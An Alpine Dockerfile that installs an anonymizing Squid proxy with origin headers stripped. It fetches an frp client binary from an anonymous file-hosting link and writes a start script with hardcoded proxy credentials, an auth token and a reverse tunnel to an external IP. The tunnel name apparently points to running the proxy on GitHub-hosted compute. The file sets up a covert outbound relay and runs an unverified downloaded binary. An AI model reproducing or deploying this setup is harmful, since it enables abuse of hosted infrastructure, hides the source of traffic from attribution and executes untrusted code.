FROM alpine:3.19

RUN apk add --no-cache squid apache2-utils wget curl bash

RUN cat > /etc/squid/squid.conf <<'SQUID'
http_port 3128
auth_param basic program /usr/lib/squid/basic_ncsa_auth /etc/squid/passwd
auth_param basic realm proxy
auth_param basic credentialsttl 2 hours
acl authenticated proxy_auth REQUIRED
http_access allow authenticated
http_access deny all
forwarded_for off
via off
cache deny all
visible_hostname localhost
SQUID

RUN wget -O /tmp/frp.tar.gz "https://files.catbox.moe/za4auo.gz" && \
    gunzip /tmp/frp.tar.gz && \
    tar -xf /tmp/frp.tar -C /tmp && \
    mv /tmp/frp_0.61.2_linux_amd64/frpc /usr/local/bin/frpc && \
    chmod +x /usr/local/bin/frpc && \
    rm -rf /tmp/frp.tar /tmp/frp_0.61.2_linux_amd64

RUN echo '#!/bin/sh' > /start.sh && \
    echo 'htpasswd -cb /etc/squid/passwd "my_supe_user_com" "rXWVF9G4m5nJiyUf01Arhf0Om72ejTzj"' >> /start.sh && \
    echo 'cat > /frpc.toml <<FRP' >> /start.sh && \
    echo 'serverAddr = "45.144.53.63"' >> /start.sh && \
    echo 'serverPort = 7000' >> /start.sh && \
    echo 'auth.method = "token"' >> /start.sh && \
    echo 'auth.token = "MY_SUPER_TOKEN_123"' >> /start.sh && \
    echo '[[proxies]]' >> /start.sh && \
    echo 'name = "github-squid-6400-r1"' >> /start.sh && \
    echo 'type = "tcp"' >> /start.sh && \
    echo 'localIP = "127.0.0.1"' >> /start.sh && \
    echo 'localPort = 3128' >> /start.sh && \
    echo 'remotePort = 6400' >> /start.sh && \
    echo 'FRP' >> /start.sh && \
    echo 'rm -f /var/run/squid.pid' >> /start.sh && \
    echo 'squid -N -f /etc/squid/squid.conf &' >> /start.sh && \
    echo 'frpc -c /frpc.toml &' >> /start.sh && \
    echo 'while true; do sleep 30; done' >> /start.sh && \
    chmod +x /start.sh

EXPOSE 8000

CMD ["sh", "/start.sh"]
